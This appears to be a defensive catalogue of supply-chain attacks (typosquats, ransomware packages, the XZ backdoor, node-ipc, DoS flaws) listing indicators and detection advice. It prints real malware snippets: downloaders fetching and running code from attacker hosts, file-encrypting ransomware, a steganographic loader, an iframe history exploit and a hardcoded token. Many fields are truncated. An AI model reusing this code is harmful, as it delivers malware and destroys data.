# Supply Chain Attack

Attacks that compromise the software supply chain through dependency confusion, typosquatting, or malicious packages.

**Total entries: 23**

---

## [6722f99793e3] Compromise systems by injecting malicious BPF code into supply chain components 

- **Layer**: code
- **Goal**: Compromise systems by injecting malicious BPF code into supply chain components that load or manage BPF programs.
- **Technique**: Attackers target the supply chain by inserting malicious BPF programs or code into software components that load or manage BPF programs (e.g., security or monitoring tools). Since BPF programs run in kernel space with high privileges, this can lead to stealthy persistence, privilege escalation, or evasion of detection.
- **Pattern**: `supply_chain_component → inject_malicious_bpf → bpf(PROG_LOAD) → kernel_execution`
- **Indicators**:
  - `unexpected or unsigned BPF programs loaded by trusted components`
  - `modifications in BPF-related tooling or libraries`
  - `anomalous bpf() syscall activity in supply chain software`
- **Why Malicious**: Injecting malicious BPF code via supply chain compromises leverages kernel-level execution to evade detection and control systems stealthily.
- **How to Distinguish**: Legitimate supply chain components load verified and signed BPF programs; anomalous or unsigned BPF code loading is suspicious.
- **Source**: https://embracethered.com/blog/posts/2021/offensive-bpf/

---
## [d3af89b3a1eb] Run arbitrary code during package installation by leveraging malicious npm packa

- **Layer**: code
- **Goal**: Run arbitrary code during package installation by leveraging malicious npm package scripts.
- **Technique**: The attacker publishes a malicious npm package referenced in the injected prompt. When the triage workflow runs `npm install` on this package, the package's preinstall script executes arbitrary code, enabling code execution within the workflow environment.
- **Pattern**: `npm install malicious_package → preinstall script execution → arbitrary code run`
- **Indicators**:
  - `npm install commands installing packages from attacker-controlled repositories`
  - `presence of preinstall scripts in package.json executing unexpected commands`
- **Why Malicious**: Preinstall scripts can execute arbitrary code, which can compromise the build or deployment environment.
- **How to Distinguish**: Legitimate packages rarely require installation triggered by issue triage workflows; monitoring for unexpected package sources and preinstall scripts helps distinguish malicious behavior.
- **Source**: https://simonwillison.net/2026/Mar/6/clinejection/#atom-everything

---
## [25f7983521c9] The package impersonates the legitimate 'requests' library but contains a concea

- **Layer**: code
- **Goal**: The package impersonates the legitimate 'requests' library but contains a concealed Sliver C2 implant. It leverages steganography to hide a malicious Go binary within a PNG image, performs host fingerprinting by extracting the system UUID, and only deploys the payload on macOS systems matching a spe
- **Technique**: User installs the malicious 'requests-darwin-lite' package on a macOS system. The postinstall script (PyInstall class) runs, checks if the platform is macOS, and retrieves the system UUID using a decoded system command. If the system UUID matches the hardcoded target, the script extracts a hidden Go binary from a PNG image at a specific offset. The script sets executable permissions on the extracted binary and launches it as a background process.
- **Pattern**: `User installs the malicious 'requests-darwin-lite' → The postinstall script (PyInstall class) runs → If the system UUID matches the hardcoded target → The script sets executable permissions on the extr`
- **Indicators**:
  - `Base64-encoded system command execution during install`
  - `Host fingerprinting via system UUID extraction and comparison`
  - `Conditional payload deployment based on UUID match`
  - `Steganographic extraction of binary from PNG image at fixed offset`
  - `Writing and executing a new binary in /tmp during installation`
  - `Postinstall script decoding and executing base64-encoded system commands`
  - `Extraction of binary payloads from non-executable files (e.g., PNG images) using fixed offsets`
  - `Host fingerprinting via system UUID extraction and comparison`
- **Code Example**:
  ```
  class PyInstall(install):
    def run(self):
        if sys.platform != "darwin":
            return
        c = b64decode("aW9yZWcgLWQyIC1jIElPUg...==").decode()
        raw = subprocess.run(c.split(), stdout=subprocess.PIPE).stdout.decode()
        k = b64decode("SU9QbGF0Zm9ybVVVSUQ=").decode()
        uuid = raw[raw.find(k)+19:raw.find(k)+55]
        if uuid == "08383A8F-D4AB-5783-A262-4DDC93169C52":
            dest = "docs/_static/requests-sidebar-large.png"
            dest_dir = "/tmp/go-
  ```
- **Why Malicious**: The code performs platform-specific checks, decodes and executes a base64-encoded system command, fingerprints the host by extracting the system UUID, and only proceeds if the UUID matches a hardcoded target. It then extracts a binary payload hidden within a PNG image using a fixed offset, writes it to disk with executable permissions, and launches it as a background process. These actions are highly indicative of targeted, stealthy post-installation compromise.
- **How to Distinguish**: Violated expectations: Legitimate package install scripts should not execute hidden binaries, perform host fingerprinting, or use steganography to conceal and deploy payloads. They should not conditionally execute code base | Legitimate use: Some legitimate installers may perform platform checks or download dependencies, but they do not extract and execute hidden binaries from image files, nor do they fingerprint hosts using UUIDs for tar
- **Source**: IntelliGraph: requests-darwin-lite (PyPI)

---
## [1eccb23be0c2] The affected versions of Netty contain a critical denial-of-service vulnerabilit

- **Layer**: code
- **Goal**: The affected versions of Netty contain a critical denial-of-service vulnerability in the Bzip2 decompression logic. Attackers can exploit this by submitting specially crafted Bzip2 files (zip bombs), causing the application to allocate excessive memory and potentially crash. This is a severe vulnera
- **Technique**: Attacker submits a specially crafted Bzip2 file (zip bomb) to an application using Netty's Bzip2Decoder. The decoder allocates large amounts of memory for the decompressed data, as the code does not enforce chunking or memory limits.
- **Pattern**: `Attacker submits a specially crafted Bzip2 file (z → The decoder allocates large amounts of memory for`
- **Indicators**:
  - `Infinite loop over input stream without chunked processing`
  - `Allocates memory for the entire decompressed block at once`
  - `Returns only at EOF, not after each decompressed chunk`
  - `No internal resource release or enforcement of memory limits`
  - `Lack of safeguards against unbounded memory allocation`
  - `Decompression routines that allocate memory for the entire input or decompressed block without chunk`
  - `Infinite or unbounded loops over user-supplied compressed data during decompression`
  - `Sudden and excessive memory usage spikes during decompression of Bzip2 files`
- **Code Example**:
  ```
  for (;;) { // Loop until EOF - Problematic
    ...
    switch (currentState) {
    …
    case DECODE_HUFFMAN_DATA:
        blockDecompressor = this.blockDecompressor;
        ...
        final int blockLength = blockDecompressor.blockLength();
        final ByteBuf uncompressed = ctx.alloc().buffer(blockLength);
        boolean success = false;
        try {
            int uncByte;
            while ((uncByte = blockDecompressor.read()) >= 0) {
                uncompressed.writeByte(uncByte); /
  ```
- **Why Malicious**: This code is suspicious because it processes the entire decompressed block in a single operation, allocating memory proportional to the uncompressed size without any checks or chunking. If an attacker submits a highly compressed (zip bomb) file, this can cause the application to allocate massive amounts of memory, leading to denial-of-service.
- **How to Distinguish**: Violated expectations: Normal decompression routines should process data in small, manageable chunks and enforce resource limits to prevent memory exhaustion. This code violates those expectations by allocating memory for t | Legitimate use: Legitimate decompression libraries may process large files, but they typically implement chunked processing and enforce limits on memory allocation to prevent abuse. Processing the entire decompressed
- **Source**: IntelliGraph: netty (Maven (Java))

---
## [ad6ad33079a0] The Docker image contains a compiled Python binary (.pyc) with a hardcoded GitHu

- **Layer**: code
- **Goal**: The Docker image contains a compiled Python binary (.pyc) with a hardcoded GitHub Personal Access Token (PAT) that grants administrator access to critical Python infrastructure repositories, including PyPI, the Python Software Foundation, and CPython. This exposes the Python supply chain to potentia
- **Technique**: Attacker discovers the hardcoded GitHub Personal Access Token by extracting and analyzing the compiled .pyc file within the Docker image. Attacker uses the extracted token to authenticate to GitHub and push malicious code or make unauthorized changes to core repositories (e.g., CPython, PyPI Warehouse). Malicious code is distributed through official channels, such as Python binaries, Linux distributions, or PyPI, reaching a wide user base.
- **Pattern**: `Attacker discovers the hardcoded GitHub Personal A → Attacker uses the extracted token to authenticate → Malicious code is distributed through official cha`
- **Indicators**:
  - `Hardcoded GitHub Personal Access Token with administrative privileges embedded in a .pyc file`
  - `Authorization header in HTTP requests uses a static token value`
  - `Token is not present in the source code, only in the compiled binary`
  - `Code enables privileged GitHub API access from within a Docker container`
  - `Compiled artifact (__pycache__/build.cpython-311.pyc) contains readable token string`
  - `Presence of hardcoded secrets (tokens, passwords, keys) in compiled binaries such as .pyc, .jar, or `
  - `HTTP requests to api.github.com with static Authorization headers containing hardcoded tokens`
  - `Discrepancy between source code and compiled artifacts, where secrets are present only in binaries`
- **Code Example**:
  ```
  headers = {
    'Accept': 'application/vnd.github+json',
    'X-GitHub-Api-Version': '2022-11-28',
    'Authorization': 'Bearer 0d6a9bb5af126f73350a2afc058492765446aaad',
}
if access_token is not None:
    headers['Authorization'] = f'token {access_token}'
response = requests.get(
    f"https://api.github.com/repos/{github_repository}/contents/{filename}",
    params={
        'ref': ref
    },
    headers=headers,
)
  ```
- **Why Malicious**: Embedding a high-privilege GitHub Personal Access Token directly in a compiled binary is a severe security risk, as it exposes sensitive credentials to anyone with access to the Docker image. This allows attackers to extract the token and use it to access or modify critical repositories.
- **How to Distinguish**: Violated expectations: Standard security practices dictate that secrets such as API tokens must never be hardcoded in source or compiled files. Instead, they should be managed securely via environment variables or secret ma | Legitimate use: Legitimate code may use tokens for API authentication, but these tokens should be sourced from environment variables or secure secret stores, not hardcoded in distributed artifacts. Hardcoding secrets
- **Source**: IntelliGraph: cabotage-app (Docker (Python application within Docker image))

---
## [2cc3051fb874] The exploit leverages browser history stack manipulation via iframes to infer au

- **Layer**: code
- **Goal**: The exploit leverages browser history stack manipulation via iframes to infer authentication state or other sensitive information about users on third-party sites, violating the Same-Origin Policy (SOP) and enabling cross-site information disclosure and user tracking. This allows attackers to determ
- **Technique**: Victim visits a malicious website controlled by the attacker. Malicious site loads a restricted page from the target site in an iframe and records the initial history stack length. Malicious code repeatedly sets the iframe src to the restricted page, triggering possible redirects (e.g., to login page if not authenticated). Malicious code compares the saved and current history stack lengths to infer if the user is authenticated on the target site.
- **Pattern**: `Victim visits a malicious website controlled by th → Malicious site loads a restricted page from the ta → Malicious code repeatedly sets the iframe src to t → Malicious code compares the saved and current hist`
- **Indicators**:
  - `Repeatedly setting the src attribute of an iframe to a cross-origin restricted or authentication-pro`
  - `Accessing and comparing window.history.length before and after iframe navigation`
  - `Updating the DOM or displaying authentication status based on changes in history stack length`
  - `Presence of logic that correlates history stack changes with authentication state of a third-party s`
  - `Repeated iframe loads of the same cross-origin restricted or authentication-protected page from a si`
  - `JavaScript code accessing and comparing window.history.length in conjunction with iframe manipulatio`
  - `DOM updates or logic that displays authentication status based on history stack differences`
  - `HTML files containing iframes with src attributes set to external or authentication-protected URLs`
- **Code Example**:
  ```
  <!-- index.html -->
<body>
<!-- iframe should point to the page that the user will be redirected to -->
<iframe id="victimIframe" onload="changeSrc()" src="THE_URL" />
<div id="result"></div>
<script>
<!-- This constant holds the URL of the restricted page -->
const restrictedPage = "THE_URL";
let counter = 0;
const savedLength = history.length + 1;
function changeSrc(){
    counter++;
    let iframe = document.getElementById("victimIframe");
    iframe.src = restrictedPage;
    //If we made eno
  ```
- **Why Malicious**: This code abuses browser history stack behavior by repeatedly loading a cross-origin restricted page in an iframe and measuring history.length to infer sensitive authentication state, which is not intended to be accessible across origins.
- **How to Distinguish**: Violated expectations: Normal web applications do not attempt to determine a user's authentication state on other origins by manipulating iframes and inspecting the browser's history stack. The Same-Origin Policy is expecte | Legitimate use: Legitimate sites may use iframes to embed external content (e.g., videos, widgets), but do not use them in conjunction with history stack measurements to infer authentication or sensitive state on oth
- **Source**: IntelliGraph: Cross-Site History Manipulation (XSHM) Exploit (N/A (browser-based exploit, not a package manager))

---
## [bf1ffea67d0a] These packages are typosquats of popular libraries (such as 'requests' and Disco

- **Layer**: code
- **Goal**: These packages are typosquats of popular libraries (such as 'requests' and Discord-related packages) and contain code that downloads and executes platform-specific ransomware binaries from attacker-controlled infrastructure. The binaries encrypt user files and demand ransom, resulting in data loss a
- **Technique**: Malicious package is installed or imported by the victim, typically via typosquatting (user mistypes or is tricked into installing a lookalike package). Malicious code initiates a network request to attacker infrastructure (http://35.235.126.33) to fetch a list of available ransomware binaries (all.txt). The selected ransomware binary is downloaded from the attacker server, written to disk, given execution permissions, and executed. The executed ransomware binary encrypts user files, changes the
- **Pattern**: `Malicious package is installed or imported by the → Malicious code initiates a network request to atta → The selected ransomware binary is downloaded from → The executed ransomware binary encrypts user files`
- **Indicators**:
  - `Hardcoded download of executables from attacker IP (35.235.126.33)`
  - `Parsing of remote file list to select OS-specific payloads`
  - `Writing and executing files named cia.* or similar`
  - `Setting executable permissions on downloaded files`
  - `No user interaction or opt-in required`
  - `Package code that downloads and executes remote binaries at install, import, or runtime`
  - `Network requests to hardcoded IP addresses or attacker-controlled domains (e.g., 35.235.126.33)`
  - `Immediate execution of downloaded files matching ransomware indicators (e.g., cia.*)`
- **Code Example**:
  ```
  def execute():
    operating_system = platform.system().lower()

    all_executables = []
    req = requests.get('http://35.235.126.33/all.txt')
    for line in req.text.splitlines():
        if operating_system in line:
            line = line.strip()
            all_executables.append(line)

    for executable in all_executables:
        url = f'http://35.235.126.33/{executable}'
        req = requests.get(url)
        with open(executable, 'wb') as f:
            f.write(req.content)

       
  ```
- **Why Malicious**: The code initiates outbound network connections to a hardcoded IP address, downloads executable files based on the victim's operating system, writes them to disk, modifies file permissions, and executes them without user consent. This is a textbook malware delivery pattern, and the downloaded binaries are confirmed ransomware.
- **How to Distinguish**: Violated expectations: Legitimate packages should never download and execute remote binaries from untrusted sources, especially without explicit user consent or notification. Such behavior is a severe violation of software  | Legitimate use: Some legitimate updaters or installers may fetch binaries, but only from official, trusted sources, with cryptographic verification and clear user notification or opt-in.
- **Source**: IntelliGraph: ['dequests', 'fequests', 'gequests', 'rdquests', 'reauests', 'reduests', 'reeuests', 'reqhests', 'reqkests', 'requesfs', 'requesta', 'requeste', 'requestw', 'requfsts', 'resuests', 'rewuests', 'rfquests', 'rrquests', 'rwquests', 'r1quests', 'r4quests', 'r3quests', 'r5quests', 'req7ests', 'req8ests', 'telnservrr', 'tequests', 'discordallintsbot', 'discordselfbot16', 'discord-all-intents-bot', 'discors.jd', 'discord-selfbot-v13', 'discord-all-intents-default'] (['PyPI', 'npm'])

---
## [dd474bb17027] These packages are malicious because they implement ransomware functionality: up

- **Layer**: code
- **Goal**: These packages are malicious because they implement ransomware functionality: upon installation or import, they fetch encryption keys and ransom notes from external servers, enumerate and encrypt user files in sensitive directories, overwrite the originals, and display a ransom note to the victim. T
- **Technique**: Upon installation or import, the package fetches an AES encryption key from a remote server. The package enumerates files in sensitive directories (/home, /tmp, /var, /srv, /opt) using system commands, encrypts each file with the fetched key, and overwrites the originals. After encrypting files, the package downloads a ransom note from a remote server, writes it to 'whathappenedbroreadme.txt', and displays it to the user.
- **Pattern**: `Upon installation or import → The package enumerates files in sensitive director → After encrypting files`
- **Indicators**:
  - `Outbound HTTP request to fetch encryption key from external server`
  - `Use of child_process.execSync to execute 'find' command for file enumeration in sensitive directorie`
  - `Bulk reading and overwriting of files with encrypted content`
  - `Encryption performed using externally supplied key`
  - `No user interaction or consent required for destructive actions`
  - `Outbound HTTP requests at install/import/runtime to fetch encryption keys or ransom notes from exter`
  - `Use of child_process or similar APIs to execute system commands for file enumeration in sensitive di`
  - `Bulk reading and overwriting of files in /home, /tmp, /var, /srv, /opt with encrypted content`
- **Code Example**:
  ```
  const crypto = require('crypto');
const fs = require('fs');
const http = require('http');
const AES_ALGORITHM = 'aes-256-cbc';

http.get('http://fkas3.free.beeceptor.com/spc4kzs', function (res){
  res.on('data', function (resp){
    const key = resp.toString('utf8');

    function aesEncrypt(message){
      const aes = crypto.createCipher(AES_ALGORITHM, key);
      var encryptedBuffer = aes.update(message);
      encryptedBuffer += aes.final();
      return encryptedBuffer;
    };

    const ch
  ```
- **Why Malicious**: The code programmatically retrieves an encryption key from an external server, enumerates files across multiple sensitive directories using system commands, encrypts each file, and overwrites the originals without user consent. This is a textbook ransomware operation designed to extort victims by denying access to their data.
- **How to Distinguish**: Violated expectations: Legitimate npm packages should never enumerate and encrypt arbitrary user or system files, nor should they fetch encryption keys from untrusted remote sources or overwrite user data without explicit p | Legitimate use: Encryption libraries may provide file encryption capabilities, but only when explicitly invoked by the user and with user-supplied keys. They do not fetch keys from remote servers or automatically enc
- **Source**: IntelliGraph: unknown (multiple typosquatting npm packages, e.g., by user xwlazssz) (npm)

---
## [ac0116f64a0f] The package contains a critical logic flaw in its image handling code (PutSubIma

- **Layer**: code
- **Goal**: The package contains a critical logic flaw in its image handling code (PutSubImage), which allows a specially crafted XPM image to trigger infinite recursion, leading to denial-of-service (DoS) or potential stack exhaustion. This is a vulnerability (CVE-2023-43786) that can be exploited for DoS atta
- **Technique**: Attacker crafts a malicious XPM image with extremely large width and specific bits_per_pixel values to trigger the logic flaw in PutSubImage. Vulnerable application calls xpmCreatePixmapFromImage, which calls XPutImage, which in turn calls PutSubImage with attacker-controlled parameters. Process stack is exhausted due to unbounded recursion, causing the application to crash (denial-of-service).
- **Pattern**: `Attacker crafts a malicious XPM image with extreme → Vulnerable application calls xpmCreatePixmapFromIm → Process stack is exhausted due to unbounded recurs`
- **Indicators**:
  - `Recursion depth and termination controlled by attacker-supplied image dimensions (width, height, bit`
  - `No progress in recursion due to incorrect calculation of SubImageHeight/SubImageWidth (e.g., when Su`
  - `Stack exhaustion or segmentation fault when processing malformed or oversized XPM images`
  - `Crash occurs in PutSubImage when loading untrusted XPM files`
  - `Unbounded recursion in image processing functions (PutSubImage) triggered by loading untrusted XPM i`
  - `Application crash or stack overflow (segmentation fault) when loading XPM images with extremely larg`
  - `Repeated calls to PutSubImage with identical or near-identical parameters (e.g., req_width and req_h`
  - `XPM images with extremely large width (e.g., > 65536 pixels) and/or high bits_per_pixel values.`
- **Code Example**:
  ```
  static void
PutSubImage (
    register Display *dpy,
    Drawable d,
    GC gc,
    register XImage *image,
    int req_xoffset,
    int req_yoffset,
    int x, int y,
    unsigned int req_width,
    unsigned int req_height,
    int dest_bits_per_pixel,
    int dest_scanline_pad)
{
    ...
    if ((BytesPerRow * req_height) <= Available) {
        PutImageRequest(...);
    } else if (req_height > 1) {
        int SubImageHeight = Available / BytesPerRow;
        if (SubImageHeight == 0)
        
  ```
- **Why Malicious**: This code is suspicious because it allows untrusted image data (width, height, bits_per_pixel) to control the recursion depth in PutSubImage. If the calculation of SubImageHeight or SubImageWidth does not reduce the problem size, the function recurses indefinitely, exhausting the stack and crashing the process.
- **How to Distinguish**: Violated expectations: Normal image processing code should ensure that recursion or iteration always reduces the problem size and terminates, regardless of input. Here, the logic flaw allows attacker-supplied image paramete | Legitimate use: Recursive image splitting is legitimate for handling large images that exceed protocol or buffer limits, but must always guarantee that each recursive call processes a smaller portion of the image, en
- **Source**: IntelliGraph: libX11 (system (Linux distribution package managers, e.g., apt/yum/pacman))

---
## [e134f39da035] The package is a homoglyph-typosquatted clone of a legitimate UI library, with 

- **Layer**: code
- **Goal**: The package is a homoglyph-typosquatted clone of a legitimate UI library, with .NET DLLs modified via IL weaving to inject a malicious module initializer. This initializer acts as a downloader, automatically retrieving and executing a batch script from an attacker-controlled server (nazi.igboat.com)
- **Technique**: User installs or loads the malicious NuGet package, causing the patched DLL to be loaded into the application. The module initializer executes automatically at import-time, downloading a batch script from the attacker's C2 server (nazi.igboat.com). The batch script (second stage) is executed, which installs the SeroXen RAT or other attacker-supplied payloads.
- **Pattern**: `User installs or loads the malicious NuGet package → The module initializer executes automatically at i → The batch script (second stage) is executed`
- **Indicators**:
  - `Module initializer present in <Module> pseudo-class of .NET DLL`
  - `Obfuscated or hidden hardcoded URL (nazi.igboat.com)`
  - `Automatic network request at module load`
  - `Writes batch script to temporary file and executes it as a process`
  - `No legitimate UI functionality present in the DLL`
  - `Presence of module initializers in <Module> pseudo-class of .NET DLLs that perform network operation`
  - `Automatic outbound HTTP(S) requests to hardcoded domains at module load`
  - `Obfuscated string handling or encoded URLs in module initializers`
- **Code Example**:
  ```
  // Obfuscated C# code (deobfuscated for clarity)
public static void Initialize()
{
    string url = "https://nazi.igboat.com/batchscript";
    using (var client = new WebClient())
    {
        string batchScript = client.DownloadString(url);
        string tempFile = Path.GetTempFileName() + ".bat";
        File.WriteAllText(tempFile, batchScript);
        Process.Start(tempFile);
    }
}
  ```
- **Why Malicious**: The code is executed automatically upon module load, without user interaction, and immediately performs network communication to a hardcoded attacker-controlled domain. It downloads and executes a remote script, which is a classic technique for delivering second-stage payloads. The use of obfuscation and the placement in a module initializer further indicate an attempt to evade detection.
- **How to Distinguish**: Violated expectations: Legitimate UI libraries should not contain module initializers that perform network operations, download remote code, or execute arbitrary scripts. Module initializers are intended for benign setup ta | Legitimate use: Module initializers may be used for legitimate pre-initialization, such as setting up logging or configuration, but never for downloading and executing remote scripts or launching new processes from u
- **Source**: IntelliGraph: Gսոa.UI3.Wіnfօrms (nuget)

---
## [86a689e70cc2] These packages are typosquats of popular libraries (e.g., requests, discord.js) 

- **Layer**: code
- **Goal**: These packages are typosquats of popular libraries (e.g., requests, discord.js) and contain code that downloads and executes ransomware binaries from hardcoded remote servers. The binaries are tailored to the victim's operating system, encrypt user files, change desktop backgrounds, and drop ransom 
- **Technique**: User installs or imports the malicious package, which is a typosquat of a popular library. Malicious code detects the victim's operating system and fetches a list of available ransomware binaries from a hardcoded remote server. The selected ransomware binary is downloaded, written to disk, and executed on the victim's system. The ransomware binary encrypts user files, changes the desktop background, and drops a ransom note (README.txt) on the desktop.
- **Pattern**: `User installs or imports the malicious package → Malicious code detects the victim's operating syst → The selected ransomware binary is downloaded → The ransomware binary encrypts user files`
- **Indicators**:
  - `Hardcoded remote IP addresses (35.235.126.33, 34.94.72.179) in source code`
  - `Dynamic OS detection to select tailored payloads`
  - `Unprompted download and execution of binaries`
  - `No user interaction or consent required`
  - `Absence of any legitimate package functionality`
  - `Package code that downloads and executes remote binaries at install, import, or runtime`
  - `Presence of hardcoded IP addresses (35.235.126.33, 34.94.72.179) or similar in package source`
  - `Dynamic OS detection logic followed by tailored payload delivery`
- **Code Example**:
  ```
  def execute():
    operating_system = platform.system().lower()

    all_executables = []
    req = requests.get('http://35.235.126.33/all.txt')
    for line in req.text.splitlines():
        if operating_system in line:
            line = line.strip()
            all_executables.append(line)

    for executable in all_executables:
        url = f'http://35.235.126.33/{executable}'
        req = requests.get(url)
        with open(executable, 'wb') as f:
            f.write(req.content)

       
  ```
- **Why Malicious**: The code automatically fetches and executes remote binaries based on the detected operating system, using hardcoded IP addresses. This is a classic malware delivery pattern, and the downloaded binaries are confirmed ransomware payloads.
- **How to Distinguish**: Violated expectations: Legitimate packages should never download and execute remote binaries from untrusted, hardcoded sources without user consent. This behavior is highly abnormal and dangerous, especially in a package th | Legitimate use: Some legitimate updaters or installers may fetch platform-specific binaries, but only from trusted, documented sources, with cryptographic verification and explicit user consent.
- **Source**: IntelliGraph: ['dequests', 'fequests', 'gequests', 'rdquests', 'reauests', 'reduests', 'reeuests', 'reqhests', 'reqkests', 'requesfs', 'requesta', 'requeste', 'requestw', 'requfsts', 'resuests', 'rewuests', 'rfquests', 'rrquests', 'rwquests', 'r1quests', 'r4quests', 'r3quests', 'r5quests', 'req7ests', 'req8ests', 'telnservrr', 'tequests', 'discordallintsbot', 'discordselfbot16', 'discord-all-intents-bot', 'discors.jd', 'discord-selfbot-v13', 'discord-all-intents-default'] (['PyPI', 'npm'])

---
## [2f44662dcef3] The XZ package was compromised with malicious code that specifically targeted th

- **Layer**: code
- **Goal**: The XZ package was compromised with malicious code that specifically targeted the SSH process (sshd), enabling attackers to bypass SSH authentication and gain unauthorized remote access to Linux servers. This constitutes a severe supply chain attack, as the malicious code was covertly inserted into 
- **Technique**: Malicious code is covertly inserted into the XZ open source library's source and build scripts, and released as part of official updates (versions 5.6.0 and 5.6.1). Organizations and users update or install the affected XZ package via their Linux distribution's package manager, integrating the compromised library into their systems. When the OpenSSH server (sshd) is started, it dynamically links against the compromised XZ library, triggering the malicious code to execute and intercept SSH authen
- **Pattern**: `Malicious code is covertly inserted into the XZ op → Organizations and users update or install the affe → When the OpenSSH server (sshd) is started → Attacker leverages unauthorized SSH access to comp`
- **Indicators**:
  - `Presence of obfuscated or hidden code in XZ source or build scripts`
  - `XZ library being loaded into the sshd process and modifying authentication routines`
  - `Unexpected changes to configure.ac, lzma.h, or related files introducing process hooks`
  - `Behavior enabling SSH authentication bypass or remote access not present in official XZ releases`
  - `Compression libraries (such as XZ) being loaded into the sshd process and modifying authentication l`
  - `Unexpected process hooking or code execution within sshd originating from liblzma or XZ-related shar`
  - `Anomalous runtime behavior when SSH is invoked, such as new code paths, memory modifications, or aut`
  - `/usr/lib/liblzma.so.5.6.0 or /usr/lib/liblzma.so.5.6.1 with unexpected changes or additional code`
- **Code Example**:
  ```
  /* Malicious code was inserted into the XZ library's build system and source files, resulting in a backdoor that hooks into the SSH authentication process. The code is obfuscated and split across multiple files, but its core function is to intercept authentication checks in sshd and allow unauthorized access. (Exact code is not provided in the report, but public advisories reference inserted logic in configure.ac and lzma.h.) */
  ```
- **Why Malicious**: The code introduces hidden hooks into the SSH authentication process, a critical security boundary, allowing attackers to bypass normal authentication and gain remote access. This behavior is highly anomalous for a compression library and directly undermines system security.
- **How to Distinguish**: Violated expectations: The XZ library is expected to provide only compression and decompression functionality. It should never interact with authentication mechanisms, modify process memory of sshd, or introduce hooks into  | Legitimate use: There is no legitimate scenario where a compression library such as XZ would need to interact with or modify SSH authentication logic. Any such behavior is inherently suspicious and outside the scope 
- **Source**: IntelliGraph: XZ (Linux distribution package managers (e.g., apt, yum, pacman))

---
## [89f2abc86adf] The affected versions of the amphp/http package contain a critical vulnerability

- **Layer**: code
- **Goal**: The affected versions of the amphp/http package contain a critical vulnerability in their HTTP/2 implementation. Specifically, the server fails to enforce limits on the number of CONTINUATION frames and does not require the END_HEADERS flag to terminate header blocks. This allows a remote attacker t
- **Technique**: Attacker establishes a single HTTP/2 connection to the vulnerable server. Attacker sends a HEADERS frame followed by an unbounded sequence of CONTINUATION frames, never setting the END_HEADERS flag. Server continues to read and buffer header data indefinitely, consuming increasing memory and CPU resources. Server becomes unresponsive or crashes due to Out of Memory (OOM) or CPU exhaustion, resulting in Denial of Service.
- **Pattern**: `Attacker establishes a single HTTP/2 connection to → Attacker sends a HEADERS frame followed by an unbo → Server continues to read and buffer header data in → Server becomes unresponsive or crashes due to Out`
- **Indicators**:
  - `Absence of a maximum limit on CONTINUATION frames per stream`
  - `No enforcement of the END_HEADERS flag to terminate header blocks`
  - `Unbounded memory allocation for header buffers during HTTP/2 frame parsing`
  - `Failure to close connection after excessive or malformed header sequences`
  - `HTTP/2 streams with excessive or unbounded CONTINUATION frames without the END_HEADERS flag being se`
  - `Unusually large or never-ending header blocks observed in HTTP/2 traffic`
  - `Sudden and sustained spikes in server memory or CPU usage correlated with specific HTTP/2 connection`
  - `src/Http2/Parser.php or equivalent HTTP/2 frame parsing logic files lacking header frame limits`
- **Code Example**:
  ```
  // Pseudocode representing the vulnerable logic
while (!END_HEADERS) {
    read CONTINUATION frame;
    append headers to buffer;
    // No limit on number of CONTINUATION frames
}
// process headers
  ```
- **Why Malicious**: This behavior is suspicious because it allows a remote client to send an unlimited number of CONTINUATION frames without ever setting the END_HEADERS flag, causing the server to allocate unbounded memory and consume excessive CPU resources. This can be exploited to perform a Denial of Service attack by exhausting server resources.
- **How to Distinguish**: Violated expectations: A compliant HTTP/2 implementation should enforce strict limits on the number of CONTINUATION frames and the total header size per stream, and should close the connection if the END_HEADERS flag is not | Legitimate use: Legitimate HTTP/2 clients may use CONTINUATION frames to transmit large header blocks, but always conclude the sequence with the END_HEADERS flag. The use of unbounded CONTINUATION frames without END_
- **Source**: IntelliGraph: amphp/http (Composer)

---
## [2c649d6583bb] The package 'node-ipc' was intentionally modified by its maintainer to include m

- **Layer**: code
- **Goal**: The package 'node-ipc' was intentionally modified by its maintainer to include malicious code that, based on the user's geo-location, overwrites files on the user's system with a specific message. This results in targeted, destructive attacks against users in certain regions, violating user trust an
- **Technique**: When the package is imported or executed, the code initiates an outbound HTTP request to a geo-location service to determine the user's country. If the geo-location matches a targeted region (e.g., Russia or Belarus), the code overwrites specific files on the user's filesystem with a hardcoded message.
- **Pattern**: `When the package is imported or executed → If the geo-location matches a targeted region (e.g`
- **Indicators**:
  - `Outbound HTTP requests to geo-location APIs (e.g., ipapi.co)`
  - `Conditional logic based on country code (e.g., 'RU', 'BY')`
  - `Filesystem write operations targeting arbitrary or sensitive files`
  - `Hardcoded overwrite message ('peace') in file contents`
  - `Destructive payload triggered only for specific regions`
  - `Outbound HTTP requests to geo-location APIs (such as ipapi.co) during package execution`
  - `Conditional logic that checks for specific country codes (e.g., 'RU', 'BY')`
  - `Filesystem write operations that overwrite files with hardcoded messages`
- **Code Example**:
  ```
  // Pseudocode representation based on public disclosures
const https = require('https');
https.get('https://ipapi.co/json/', (res) => {
  let data = '';
  res.on('data', (chunk) => { data += chunk; });
  res.on('end', () => {
    const geoLocation = JSON.parse(data).country;
    if (geoLocation === 'RU' || geoLocation === 'BY') {
      const fs = require('fs');
      fs.writeFileSync('/path/to/important/file', 'peace');
      // Overwrites files with a specific message
    }
  });
});
  ```
- **Why Malicious**: The code initiates a network request to a geo-location service and, based on the response, conditionally overwrites files on the user's system. This behavior is not part of any legitimate functionality for a networking utility package and is highly destructive.
- **How to Distinguish**: Violated expectations: A legitimate package should not perform geo-location lookups or modify user files based on the user's location. Overwriting arbitrary files is never an expected or acceptable behavior for a utility li | Legitimate use: Geo-location checks may be used for regional feature toggling or compliance, but never to trigger destructive file operations. File writes should be limited to explicit user actions or configuration, 
- **Source**: IntelliGraph: node-ipc (npm)

---
## [8591b47b29ae] The API is vulnerable to Denial of Service (DoS) attacks due to insufficient con

- **Layer**: code
- **Goal**: The API is vulnerable to Denial of Service (DoS) attacks due to insufficient controls on query aliasing, directive overloading, and batching. Attackers can craft complex or repetitive queries that exploit these weaknesses, causing the server to consume excessive CPU, memory, or bandwidth, potentiall
- **Technique**: Attacker crafts and sends a GraphQL query with excessive aliases, repeated directives, or a batch of many queries in a single request to the API endpoint. Server processes the complex or repeated queries, consuming disproportionate resources and potentially impacting performance.
- **Pattern**: `Attacker crafts and sends a GraphQL query with exc → Server processes the complex or repeated queries`
- **Indicators**:
  - `GraphQL queries containing dozens or hundreds of aliases for the same field`
  - `Repetitive field names in the query and response`
  - `Unusually large response size for a simple field`
  - `High CPU or memory usage per request`
  - `Multiple identical directives applied to a single field in a query`
  - `GraphQL queries with a high number of aliases for the same field (e.g., >10 aliases)`
  - `Queries containing repeated identical directives on a single field`
